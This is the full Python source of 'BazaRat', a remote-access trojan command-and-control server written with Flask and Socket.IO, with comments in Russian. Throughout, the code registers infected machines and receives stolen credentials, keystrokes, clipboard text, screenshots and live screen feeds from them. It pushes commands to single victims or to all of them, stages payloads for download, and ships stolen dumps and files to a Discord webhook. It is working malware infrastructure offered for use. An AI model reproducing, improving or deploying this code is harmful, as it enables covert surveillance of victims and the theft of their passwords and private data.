"""
BazaRat — C2 server
Flask + Flask-SocketIO, деплой на Render.
Все уведомления — только в Discord Webhook.
"""

# eventlet НЕ используется. Запуск: gunicorn -k gthread --threads 8 app:app

import os
import io
import json
import time
import uuid
import hmac
import base64
import sqlite3
import secrets
import zipfile
import logging
import threading
from datetime import datetime, timezone
from contextlib import contextmanager

import requests
from flask import (
    Flask, request, jsonify, session, send_from_directory, abort, g
)
from flask_socketio import SocketIO, emit, join_room, leave_room

# ────────────────────────────────────────────────────────────────────────────
#  КОНФИГ
# ────────────────────────────────────────────────────────────────────────────

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DB_PATH = os.path.join(BASE_DIR, "bazarat.db")
UPLOAD_DIR = os.path.join(BASE_DIR, "uploads")
STAGE_DIR = os.path.join(UPLOAD_DIR, "staged")
os.makedirs(UPLOAD_DIR, exist_ok=True)
os.makedirs(STAGE_DIR, exist_ok=True)

PANEL_PASSWORD = os.environ.get("PANEL_PASSWORD", "bazarat")
AGENT_KEY = os.environ.get("AGENT_KEY", "baza-agent-key-change-me")
WEBHOOK_URL = os.environ.get("WEBHOOK_URL", "").strip()
SECRET_KEY = os.environ.get("SECRET_KEY", secrets.token_hex(32))
PORT = int(os.environ.get("PORT", "5000"))
TOKEN_TTL = int(os.environ.get("TOKEN_TTL", "86400"))
MAX_UPLOAD_MB = int(os.environ.get("MAX_UPLOAD_MB", "32"))
MAX_LOGS_PER_AGENT = 4000
DISCORD_FILE_MB = int(os.environ.get("DISCORD_FILE_MB", "8"))
CLICK_DISCORD_EVERY = int(os.environ.get("CLICK_DISCORD_EVERY", "60"))

ONLINE_WINDOW = 120

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)-7s | %(message)s",
    datefmt="%H:%M:%S",
)
log = logging.getLogger("bazarat")

COLOR_OK = 0x22C55E
COLOR_INFO = 0x5865F2
COLOR_WARN = 0xF59E0B
COLOR_ERR = 0xEF4444
COLOR_CRED = 0x34D399

# ────────────────────────────────────────────────────────────────────────────
#  БАЗА
# ────────────────────────────────────────────────────────────────────────────

_db_lock = threading.RLock()


@contextmanager
def conn():
    c = sqlite3.connect(DB_PATH, timeout=25, check_same_thread=False)
    c.row_factory = sqlite3.Row
    try:
        with _db_lock:
            yield c
            c.commit()
    finally:
        c.close()


def init_db():
    with conn() as c:
        c.execute("PRAGMA journal_mode=WAL")
        c.execute("PRAGMA synchronous=NORMAL")
        c.executescript(
            """
            CREATE TABLE IF NOT EXISTS agents (
                hwid        TEXT PRIMARY KEY,
                hostname    TEXT,
                username    TEXT,
                os_name     TEXT,
                ip          TEXT,
                country     TEXT,
                first_seen  REAL,
                last_seen   REAL,
                online      INTEGER DEFAULT 0,
                note        TEXT DEFAULT ''
            );
            CREATE TABLE IF NOT EXISTS logs (
                id      INTEGER PRIMARY KEY AUTOINCREMENT,
                hwid    TEXT,
                ts      REAL,
                level   TEXT,
                text    TEXT
            );
            CREATE TABLE IF NOT EXISTS commands (
                id      INTEGER PRIMARY KEY AUTOINCREMENT,
                hwid    TEXT,
                action  TEXT,
                args    TEXT,
                ts      REAL
            );
            CREATE TABLE IF NOT EXISTS online_stats (
                id      INTEGER PRIMARY KEY AUTOINCREMENT,
                ts      REAL,
                online  INTEGER,
                total   INTEGER
            );
            CREATE TABLE IF NOT EXISTS chat_messages (
                id      INTEGER PRIMARY KEY AUTOINCREMENT,
                hwid    TEXT,
                ts      REAL,
                who     TEXT,
                text    TEXT,
                url     TEXT
            );
            CREATE INDEX IF NOT EXISTS idx_logs_hwid ON logs(hwid, id);
            CREATE INDEX IF NOT EXISTS idx_stats_ts ON online_stats(ts);
            CREATE INDEX IF NOT EXISTS idx_chat_hwid ON chat_messages(hwid, id);
            """
        )


def now() -> float:
    return time.time()


def fmt_ts(ts) -> str:
    if not ts:
        return "—"
    return datetime.fromtimestamp(ts, tz=timezone.utc).strftime("%d.%m %H:%M:%S")


def db_log(hwid: str, text: str, level: str = "info"):
    try:
        with conn() as c:
            c.execute(
                "INSERT INTO logs (hwid, ts, level, text) VALUES (?,?,?,?)",
                (hwid, now(), level, str(text)[:20000]),
            )
            c.execute(
                "DELETE FROM logs WHERE hwid=? AND id NOT IN "
                "(SELECT id FROM logs WHERE hwid=? ORDER BY id DESC LIMIT ?)",
                (hwid, hwid, MAX_LOGS_PER_AGENT),
            )
    except Exception as exc:
        log.warning("db_log failed: %s", exc)

    socketio.emit(
        "log",
        {"hwid": hwid, "level": level, "text": str(text), "ts": fmt_ts(now())},
        to="panel",
    )


def touch_agent(hwid: str, online: int = 1):
    try:
        with conn() as c:
            c.execute("UPDATE agents SET last_seen=?, online=? WHERE hwid=?", (now(), online, hwid))
    except Exception as exc:
        log.warning("touch_agent failed: %s", exc)


def snapshot_stats():
    try:
        with conn() as c:
            online = c.execute(
                "SELECT COUNT(*) FROM agents WHERE online=1 AND last_seen>?",
                (now() - ONLINE_WINDOW,),
            ).fetchone()[0]
            total = c.execute("SELECT COUNT(*) FROM agents").fetchone()[0]
            c.execute("INSERT INTO online_stats (ts, online, total) VALUES (?,?,?)",
                      (now(), online, total))
    except Exception as exc:
        log.warning("snapshot_stats: %s", exc)


# ────────────────────────────────────────────────────────────────────────────
#  DISCORD
# ────────────────────────────────────────────────────────────────────────────

def _embed(title: str, desc: str = "", color: int = COLOR_INFO, fields: list = None) -> dict:
    e = {
        "title": str(title)[:250],
        "description": str(desc)[:3900],
        "color": color,
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "footer": {"text": "BazaRat C2"},
    }
    if fields:
        e["fields"] = [
            {
                "name": str(f[0])[:250],
                "value": str(f[1])[:1000] or "—",
                "inline": bool(f[2]) if len(f) > 2 else True,
            }
            for f in fields[:24]
        ]
    return e


def send_discord_embed(title: str, desc: str = "", color: int = COLOR_INFO,
                       fields: list = None, files: list = None,
                       content: str = None) -> bool:
    if not WEBHOOK_URL:
        return False

    def _worker():
        try:
            payload = {"username": "BazaRat"}
            if content:
                payload["content"] = str(content)[:1900]
            payload["embeds"] = [_embed(title, desc, color, fields)]

            limit = DISCORD_FILE_MB * 1024 * 1024
            safe_files = []
            for field, (fname, blob) in (files or [])[:8]:
                if blob and len(blob) <= limit:
                    safe_files.append((field, (str(fname)[:100], blob, "application/octet-stream")))

            if safe_files:
                r = requests.post(
                    WEBHOOK_URL,
                    data={"payload_json": json.dumps(payload)},
                    files=safe_files,
                    timeout=120,
                )
            else:
                r = requests.post(WEBHOOK_URL, json=payload, timeout=30)

            if r.status_code not in (200, 204):
                log.warning("discord %s: %s", r.status_code, r.text[:200])
        except Exception as exc:
            log.warning("discord error: %s", exc)

    threading.Thread(target=_worker, daemon=True).start()
    return True


def notify_new_agent(hwid: str, hostname: str, username: str, os_name: str, ip: str):
    send_discord_embed(
        "🟢 Новый агент BazaRat",
        "Устройство подключилось к C2.",
        COLOR_OK,
        [("Host", hostname, True), ("User", username, True),
         ("OS", os_name, False), ("IP", ip, True), ("HWID", hwid, False)],
    )


def notify_creds(hwid: str, hostname: str, kind: str, count: int, sample: str = ""):
    if not count:
        return
    send_discord_embed(
        f"🔐 Слитые данные: {kind}",
        f"Найдено **{count}** записей.\n```\n{sample[:1500] or '—'}\n```",
        COLOR_CRED,
        [("Хост", hostname, True), ("Агент", hwid[:16], True)],
    )


def notify_important(hwid: str, hostname: str, text: str, level: str = "info"):
    color = {"err": COLOR_ERR, "warn": COLOR_WARN, "ok": COLOR_OK}.get(level, COLOR_INFO)
    send_discord_embed(
        f"⚙️ {text[:180]}",
        f"Агент `{hwid[:16]}` на `{hostname}`",
        color,
        [("Уровень", level, True)],
    )


# ────────────────────────────────────────────────────────────────────────────
#  ПРИЛОЖЕНИЕ
# ────────────────────────────────────────────────────────────────────────────

app = Flask(__name__, static_folder=None)
app.config.update(
    SECRET_KEY=SECRET_KEY,
    MAX_CONTENT_LENGTH=MAX_UPLOAD_MB * 1024 * 1024,
    SESSION_COOKIE_SAMESITE="Lax",
)

socketio = SocketIO(
    app,
    cors_allowed_origins="*",
    async_mode="threading",
    max_http_buffer_size=24 * 1024 * 1024,
    ping_interval=20,
    ping_timeout=45,
)

_tokens: dict[str, float] = {}
_subscriptions: dict[str, set] = {}
_state_lock = threading.RLock()
_online_sids: dict[str, str] = {}
_panel_sids: set = set()
_last_click_post: dict[str, float] = {}


def issue_token() -> str:
    tok = secrets.token_urlsafe(32)
    with _state_lock:
        _tokens[tok] = now() + TOKEN_TTL
    return tok


def valid_token(tok: str) -> bool:
    if not tok:
        return False
    with _state_lock:
        exp = _tokens.get(tok)
        if not exp:
            return False
        if exp < now():
            _tokens.pop(tok, None)
            return False
        return True


def check_agent_key(key: str) -> bool:
    return hmac.compare_digest(str(key or ""), AGENT_KEY)


def panel_token_ok() -> bool:
    tok = request.headers.get("X-Token") or request.args.get("token", "")
    return valid_token(tok)


def safe_name(name: str) -> str:
    keep = "".join(c for c in name if c.isalnum() or c in "._- ")
    return keep.strip().replace(" ", "_")[:120] or "file.bin"


def agent_hostname(hwid: str) -> str:
    try:
        with conn() as c:
            row = c.execute("SELECT hostname FROM agents WHERE hwid=?", (hwid,)).fetchone()
        return row["hostname"] if row else "?"
    except Exception:
        return "?"


def staged_token(name: str) -> str:
    return hmac.new(SECRET_KEY.encode(), name.encode(), "sha256").hexdigest()[:16]


# ── HTTP ────────────────────────────────────────────────────────────────────

@app.route("/health")
def health():
    return jsonify(ok=True, ts=now())


@app.route("/")
def index():
    return send_from_directory(os.path.join(BASE_DIR, "templates"), "panel.html")


@app.route("/staged/<token>/<path:name>")
def staged(token, name):
    if not hmac.compare_digest(token, staged_token(name)):
        abort(403)
    return send_from_directory(STAGE_DIR, name)


@app.route("/api/login", methods=["POST"])
def api_login():
    data = request.get_json(silent=True) or {}
    pwd = str(data.get("password", ""))
    if not hmac.compare_digest(pwd, PANEL_PASSWORD):
        time.sleep(0.4)
        return jsonify(ok=False, error="Неверный пароль"), 401
    return jsonify(ok=True, token=issue_token(), ttl=TOKEN_TTL)


@app.route("/api/webhooktest", methods=["POST"])
def api_webhooktest():
    if not panel_token_ok():
        return jsonify(ok=False, error="unauthorized"), 401
    if not WEBHOOK_URL:
        return jsonify(ok=False, error="WEBHOOK_URL не задан"), 400
    send_discord_embed("✅ Тест вебхука", "Связь с Discord установлена.", COLOR_OK)
    return jsonify(ok=True)


@app.route("/api/agents")
def api_agents():
    if not panel_token_ok():
        return jsonify(ok=False, error="unauthorized"), 401

    with conn() as c:
        rows = c.execute(
            "SELECT hwid, hostname, username, os_name, ip, first_seen, last_seen, online, note "
            "FROM agents ORDER BY online DESC, last_seen DESC LIMIT 300"
        ).fetchall()

    out = []
    for r in rows:
        online = r["online"] and (now() - (r["last_seen"] or 0) < ONLINE_WINDOW)
        out.append({
            "hwid": r["hwid"],
            "hostname": r["hostname"],
            "username": r["username"],
            "os": r["os_name"],
            "ip": r["ip"],
            "first_seen": fmt_ts(r["first_seen"]),
            "last_seen": fmt_ts(r["last_seen"]),
            "online": bool(online),
            "note": r["note"],
        })
    return jsonify(ok=True, agents=out)


@app.route("/api/logs/<hwid>")
def api_logs(hwid):
    if not panel_token_ok():
        return jsonify(ok=False, error="unauthorized"), 401
    with conn() as c:
        rows = c.execute(
            "SELECT level, text, ts FROM logs WHERE hwid=? ORDER BY id DESC LIMIT 500",
            (hwid,),
        ).fetchall()
    return jsonify(ok=True, logs=[
        {"level": r["level"], "text": r["text"], "ts": fmt_ts(r["ts"])}
        for r in reversed(rows)
    ])


@app.route("/api/chat/<hwid>")
def api_chat(hwid):
    if not panel_token_ok():
        return jsonify(ok=False, error="unauthorized"), 401
    with conn() as c:
        rows = c.execute(
            "SELECT who, text, url, ts FROM chat_messages WHERE hwid=? ORDER BY id DESC LIMIT 300",
            (hwid,),
        ).fetchall()
    return jsonify(ok=True, messages=[
        {"who": r["who"], "text": r["text"], "url": r["url"], "ts": fmt_ts(r["ts"])}
        for r in reversed(rows)
    ])


@app.route("/api/stats24h")
def api_stats24h():
    if not panel_token_ok():
        return jsonify(ok=False, error="unauthorized"), 401

    start = now() - 86400
    with conn() as c:
        rows = c.execute(
            "SELECT ts, online, total FROM online_stats WHERE ts>? ORDER BY ts", (start,)
        ).fetchall()

    buckets = [{"hour": h, "online": 0, "total": 0, "samples": 0} for h in range(24)]
    for r in rows:
        idx = int((r["ts"] - start) // 3600)
        idx = max(0, min(23, idx))
        b = buckets[idx]
        b["online"] += r["online"]
        b["total"] = max(b["total"], r["total"])
        b["samples"] += 1

    for b in buckets:
        b["online"] = round(b["online"] / b["samples"], 2) if b["samples"] else 0
        b.pop("samples")
    return jsonify(ok=True, buckets=buckets)


@app.route("/api/dump/<hwid>", methods=["POST"])
def api_dump(hwid):
    if not panel_token_ok():
        return jsonify(ok=False, error="unauthorized"), 401

    host = agent_hostname(hwid)
    buf = io.BytesIO()

    with conn() as c:
        agent = c.execute("SELECT * FROM agents WHERE hwid=?", (hwid,)).fetchone()
        logs = c.execute("SELECT ts, level, text FROM logs WHERE hwid=? ORDER BY id", (hwid,)).fetchall()
        cmds = c.execute("SELECT ts, action, args FROM commands WHERE hwid=? ORDER BY id", (hwid,)).fetchall()

    if not agent:
        return jsonify(ok=False, error="агент не найден"), 404

    try:
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
            info = {
                "hwid": agent["hwid"],
                "hostname": agent["hostname"],
                "username": agent["username"],
                "os": agent["os_name"],
                "ip": agent["ip"],
                "first_seen": fmt_ts(agent["first_seen"]),
                "last_seen": fmt_ts(agent["last_seen"]),
                "note": agent["note"],
                "dump_time": datetime.now(timezone.utc).isoformat(),
            }
            z.writestr("agent.json", json.dumps(info, ensure_ascii=False, indent=2))

            log_text = "\n".join(
                f"{fmt_ts(r['ts'])} [{r['level']}] {r['text']}" for r in logs
            ) or "(пусто)"
            z.writestr("logs.txt", log_text)

            cmd_text = "\n".join(
                f"{fmt_ts(r['ts'])} {r['action']} {r['args']}" for r in cmds
            ) or "(пусто)"
            z.writestr("commands.txt", cmd_text)

            prefix = hwid[:10]
            packed = 0
            for fn in os.listdir(UPLOAD_DIR):
                full = os.path.join(UPLOAD_DIR, fn)
                if not os.path.isfile(full) or prefix not in fn:
                    continue
                try:
                    if os.path.getsize(full) > DISCORD_FILE_MB * 1024 * 1024:
                        continue
                    with open(full, "rb") as fh:
                        z.writestr(f"files/{fn}", fh.read())
                    packed += 1
                except Exception as exc:
                    log.warning("dump file %s: %s", fn, exc)

            z.writestr("README.txt",
                       f"Дамп агента {hwid}\nЛогов: {len(logs)}\nКоманд: {len(cmds)}\n"
                       f"Файлов упаковано: {packed}\n")
    except Exception as exc:
        log.warning("dump zip: %s", exc)
        return jsonify(ok=False, error=str(exc)), 500

    blob = buf.getvalue()
    name = f"dump_{safe_name(host)}_{int(now())}.zip"
    send_discord_embed(
        "📦 Полный дамп агента",
        f"Хост: `{host}`\nАгент: `{hwid[:16]}`\nРазмер архива: {len(blob)} б",
        COLOR_INFO,
        [("Логов", len(logs), True), ("Команд", len(cmds), True)],
        files=[("file", (name, blob))],
    )
    db_log(hwid, f"Выгружен полный дамп ({len(blob)} б)", "ok")
    return jsonify(ok=True, size=len(blob))


@app.route("/api/agent/<hwid>", methods=["DELETE"])
def api_agent_delete(hwid):
    if not panel_token_ok():
        return jsonify(ok=False, error="unauthorized"), 401
    with conn() as c:
        c.execute("DELETE FROM agents WHERE hwid=?", (hwid,))
        c.execute("DELETE FROM logs WHERE hwid=?", (hwid,))
    socketio.emit("agents_changed", {}, to="panel")
    return jsonify(ok=True)


@app.route("/api/agent/<hwid>/note", methods=["POST"])
def api_agent_note(hwid):
    if not panel_token_ok():
        return jsonify(ok=False, error="unauthorized"), 401
    note = str((request.get_json(silent=True) or {}).get("note", ""))[:200]
    with conn() as c:
        c.execute("UPDATE agents SET note=? WHERE hwid=?", (note, hwid))
    socketio.emit("agents_changed", {}, to="panel")
    return jsonify(ok=True)


@app.route("/api/upload", methods=["POST"])
def api_upload():
    if not check_agent_key(request.headers.get("X-Agent-Key", "")):
        return jsonify(ok=False, error="bad agent key"), 403

    hwid = request.form.get("hwid", "unknown")
    kind = request.form.get("kind", "file")
    f = request.files.get("file")
    if not f:
        return jsonify(ok=False, error="no file"), 400

    blob = f.read()
    if len(blob) > MAX_UPLOAD_MB * 1024 * 1024:
        return jsonify(ok=False, error="too big"), 413

    name = f"{kind}_{hwid[:10]}_{int(now())}_{safe_name(f.filename)}"
    with open(os.path.join(UPLOAD_DIR, name), "wb") as fh:
        fh.write(blob)

    send_discord_embed(
        f"📦 Загрузка: {kind}",
        f"Файл: `{f.filename}`\nРазмер: {len(blob)} б",
        COLOR_OK,
        [("Агент", hwid[:16], True), ("Хост", agent_hostname(hwid), True)],
        files=[("file", (f.filename or name, blob))],
    )
    db_log(hwid, f"Загружен файл {kind}: {f.filename} ({len(blob)} б)", "ok")
    return jsonify(ok=True)


@app.route("/api/stage", methods=["POST"])
def api_stage():
    if not panel_token_ok():
        return jsonify(ok=False, error="unauthorized"), 401
    f = request.files.get("file")
    if not f:
        return jsonify(ok=False, error="no file"), 400

    name = f"{int(now())}_{uuid.uuid4().hex[:6]}_{safe_name(f.filename)}"
    path = os.path.join(STAGE_DIR, name)
    f.save(path)
    size = os.path.getsize(path)

    host = request.headers.get("X-Forwarded-Host") or request.host
    scheme = request.headers.get("X-Forwarded-Proto", request.scheme)
    url = f"{scheme}://{host}/staged/{staged_token(name)}/{name}"
    log.info("staged %s (%s b)", name, size)
    return jsonify(ok=True, url=url, name=f.filename, size=size)


@app.errorhandler(413)
def too_big(_e):
    return jsonify(ok=False, payload_too_large=True, error="payload too large"), 413


# ── SOCKET.IO ───────────────────────────────────────────────────────────────

@socketio.on("connect")
def on_connect(auth):
    auth = auth or {}
    role = auth.get("role")

    if role == "agent":
        if not check_agent_key(auth.get("key")):
            log.warning("agent rejected: bad key (got %r)", (auth.get("key") or "")[:24])
            return False
        hwid = str(auth.get("hwid") or uuid.uuid4().hex)[:64]
        join_room(hwid)
        with _state_lock:
            _online_sids[hwid] = request.sid
        register_agent(hwid, auth)
        return True

    if role == "panel":
        if not valid_token(auth.get("token")):
            log.warning("panel rejected: bad token (got %r)", (auth.get("token") or "")[:8])
            return False
        join_room("panel")
        with _state_lock:
            _panel_sids.add(request.sid)
        emit("hello", {"ok": True})
        return True

    log.warning("connect rejected: unknown role %r", role)
    return False


def register_agent(hwid: str, info: dict):
    ip = (request.headers.get("X-Forwarded-For") or request.remote_addr or "").split(",")[0].strip()
    hostname = str(info.get("hostname", "?"))[:120]
    username = str(info.get("username", "?"))[:120]
    os_name = str(info.get("os", "?"))[:160]

    with conn() as c:
        row = c.execute("SELECT hwid FROM agents WHERE hwid=?", (hwid,)).fetchone()
        if row:
            c.execute(
                "UPDATE agents SET hostname=?, username=?, os_name=?, ip=?, last_seen=?, online=1 WHERE hwid=?",
                (hostname, username, os_name, ip, now(), hwid),
            )
            fresh = False
        else:
            c.execute(
                "INSERT INTO agents (hwid, hostname, username, os_name, ip, first_seen, last_seen, online) "
                "VALUES (?,?,?,?,?,?,?,1)",
                (hwid, hostname, username, os_name, ip, now(), now()),
            )
            fresh = True

    log.info("agent online: %s (%s@%s) ip=%s", hwid, username, hostname, ip)
    socketio.emit("agents_changed", {}, to="panel")
    snapshot_stats()

    if fresh:
        notify_new_agent(hwid, hostname, username, os_name, ip)

    socketio.emit("log", {
        "hwid": hwid, "level": "ok",
        "text": f"Подключение: {username}@{hostname} [{ip}]", "ts": fmt_ts(now()),
    }, to="panel")


@socketio.on("disconnect")
def on_disconnect():
    hwid = None
    with _state_lock:
        _panel_sids.discard(request.sid)
        for h, sid in list(_online_sids.items()):
            if sid == request.sid:
                hwid = h
                _online_sids.pop(h, None)
                break
    if hwid:
        touch_agent(hwid, 0)
        db_log(hwid, "Агент отключился", "warn")
        socketio.emit("agents_changed", {}, to="panel")
        snapshot_stats()


@socketio.on("agent_hello")
def on_agent_hello(_data=None):
    pass


@socketio.on("ping")
def on_ping():
    emit("pong")


@socketio.on("screen")
def on_screen(data):
    hwid = (data or {}).get("hwid")
    if not hwid:
        return
    touch_agent(hwid, 1)
    room = f"screen:{hwid}"
    if room in _subscriptions and _subscriptions[room]:
        socketio.emit("screen", data, to=room)


@socketio.on("click_batch")
def on_click_batch(data):
    data = data or {}
    hwid = data.get("hwid", "?")
    shots = data.get("shots") or []
    if not shots:
        return

    touch_agent(hwid, 1)
    socketio.emit("click_batch", data, to="panel")
    db_log(hwid, f"🖱 Click-Screenshot: {len(shots)} снимков", "click")

    with _state_lock:
        last = _last_click_post.get(hwid, 0)
        if now() - last < CLICK_DISCORD_EVERY:
            return
        _last_click_post[hwid] = now()

    files = []
    for i, s in enumerate(shots[:3]):
        img = (s.get("img") or "")
        if "," not in img:
            continue
        try:
            raw = base64.b64decode(img.split(",", 1)[1])
        except Exception:
            continue
        files.append(("file", (f"click_{i}_{int(now())}.jpg", raw)))

    if files:
        send_discord_embed(
            "🖱 Click-Screenshot",
            f"Хост: `{agent_hostname(hwid)}`\nКликов в пачке: {len(shots)}",
            COLOR_WARN,
            [("Агент", hwid[:16], True)],
            files=files,
        )


@socketio.on("fs")
def on_fs(data):
    data = data or {}
    socketio.emit("fs", data, to="panel")


@socketio.on("creds")
def on_creds(data):
    data = data or {}
    hwid = data.get("hwid", "?")
    kind = data.get("kind", "creds")
    count = int(data.get("count") or 0)
    sample = data.get("sample") or ""

    if count > 0:
        db_log(hwid, f"🔐 {kind}: найдено {count}", "creds")
        notify_creds(hwid, agent_hostname(hwid), kind, count, sample)
    else:
        db_log(hwid, f"🔐 {kind}: пусто", "info")


@socketio.on("agent_log")
def on_agent_log(data):
    data = data or {}
    level = data.get("level", "info")
    hwid = data.get("hwid", "?")
    text = data.get("text", "")
    db_log(hwid, text, level)

    important = (
        level in ("warn", "err")
        or "[stealth]" in text
        or "[stealer]" in text
        or "stealth-набор" in text
    )
    if important:
        notify_important(hwid, agent_hostname(hwid), text, level)


@socketio.on("agent_result")
def on_agent_result(data):
    data = data or {}
    hwid = data.get("hwid", "?")
    ok = data.get("ok", True)
    db_log(hwid, f"[{data.get('task','task')}] {data.get('data','')}", "ok" if ok else "err")


@socketio.on("keylog")
def on_keylog(data):
    data = data or {}
    socketio.emit("keylog", data, to="panel")
    db_log(data.get("hwid", "?"), f"⌨ {data.get('keys','')}", "key")


@socketio.on("clipboard")
def on_clipboard(data):
    data = data or {}
    socketio.emit("clipboard", data, to="panel")
    db_log(data.get("hwid", "?"), f"📋 {data.get('text','')}", "clip")


@socketio.on("chat")
def on_chat(data):
    data = data or {}
    hwid = data.get("hwid", "?")
    text = data.get("text", "")
    url = data.get("url", "")
    is_file = bool(data.get("file"))

    socketio.emit("chat", data, to="panel")
    label = f"📎 {text}" if is_file else text
    db_log(hwid, f"💬 {label}", "chat")

    try:
        with conn() as c:
            c.execute(
                "INSERT INTO chat_messages (hwid, ts, who, text, url) VALUES (?,?,?,?,?)",
                (hwid, now(), "them", text, url),
            )
            c.execute(
                "DELETE FROM chat_messages WHERE hwid=? AND id NOT IN "
                "(SELECT id FROM chat_messages WHERE hwid=? ORDER BY id DESC LIMIT 300)",
                (hwid, hwid),
            )
    except Exception as exc:
        log.warning("chat persist: %s", exc)


@socketio.on("subscribe")
def on_subscribe(data):
    hwid = (data or {}).get("hwid")
    if not hwid:
        return
    room = f"screen:{hwid}"
    join_room(room)
    with _state_lock:
        _subscriptions.setdefault(room, set()).add(request.sid)
    emit("subscribed", {"hwid": hwid})


@socketio.on("unsubscribe")
def on_unsubscribe(data):
    hwid = (data or {}).get("hwid")
    if not hwid:
        return
    room = f"screen:{hwid}"
    leave_room(room)
    with _state_lock:
        _subscriptions.get(room, set()).discard(request.sid)


@socketio.on("command")
def on_command(data):
    data = data or {}
    hwid = data.get("hwid")
    action = data.get("action")
    if not hwid or not action:
        return

    task_id = uuid.uuid4().hex[:10]
    payload = {"action": action, "args": data.get("args") or {}, "task": task_id}

    with conn() as c:
        c.execute("INSERT INTO commands (hwid, action, args, ts) VALUES (?,?,?,?)",
                  (hwid, action, json.dumps(payload["args"], ensure_ascii=False), now()))

    if action == "chat:msg":
        text = (payload["args"] or {}).get("text", "")
        try:
            with conn() as c:
                c.execute(
                    "INSERT INTO chat_messages (hwid, ts, who, text, url) VALUES (?,?,?,?,?)",
                    (hwid, now(), "me", text, ""),
                )
        except Exception as exc:
            log.warning("chat persist me: %s", exc)
    elif action == "chat:file":
        text = (payload["args"] or {}).get("name", "файл")
        url = (payload["args"] or {}).get("url", "")
        try:
            with conn() as c:
                c.execute(
                    "INSERT INTO chat_messages (hwid, ts, who, text, url) VALUES (?,?,?,?,?)",
                    (hwid, now(), "me", text, url),
                )
        except Exception as exc:
            log.warning("chat persist file: %s", exc)

    socketio.emit("cmd", payload, to=hwid)
    emit("command_sent", {"hwid": hwid, "action": action, "task": task_id})
    db_log(hwid, f"→ {action} {payload['args']}", "cmd")


@socketio.on("broadcast")
def on_broadcast(data):
    if request.sid not in _panel_sids:
        log.warning("broadcast rejected: sid %r not panel", request.sid)
        return
    data = data or {}
    action = data.get("action")
    if not action:
        return
    with conn() as c:
        rows = c.execute("SELECT hwid FROM agents WHERE online=1").fetchall()
    sent = 0
    for r in rows:
        payload = {"action": action, "args": data.get("args") or {}, "task": uuid.uuid4().hex[:10]}
        socketio.emit("cmd", payload, to=r["hwid"])
        sent += 1
    emit("toast", {"text": f"Разослано {sent} агентам: {action}", "level": "ok"})


# ── фоновый watchdog ────────────────────────────────────────────────────────

def watchdog():
    tick = 0
    while True:
        try:
            cutoff = now() - ONLINE_WINDOW
            with conn() as c:
                c.execute("UPDATE agents SET online=0 WHERE online=1 AND last_seen<?", (cutoff,))
            with _state_lock:
                for t, exp in list(_tokens.items()):
                    if exp < now():
                        _tokens.pop(t, None)

            if tick % 5 == 0:
                snapshot_stats()

            if tick % 60 == 0:
                with conn() as c:
                    c.execute("DELETE FROM online_stats WHERE ts<?", (now() - 7 * 86400,))

            if tick % 10 == 0:
                limit = now() - 86400
                for fn in os.listdir(STAGE_DIR):
                    full = os.path.join(STAGE_DIR, fn)
                    try:
                        if os.path.getmtime(full) < limit:
                            os.remove(full)
                    except Exception:
                        pass
        except Exception as exc:
            log.warning("watchdog: %s", exc)
        tick += 1
        time.sleep(60)


# ── точка входа ─────────────────────────────────────────────────────────────

init_db()
snapshot_stats()
threading.Thread(target=watchdog, daemon=True).start()

if __name__ == "__main__":
    log.info("BazaRat server on 0.0.0.0:%s (discord: %s, async: threading)",
             PORT, "on" if WEBHOOK_URL else "off")
    socketio.run(app, host="0.0.0.0", port=PORT, allow_unsafe_werkzeug=True)
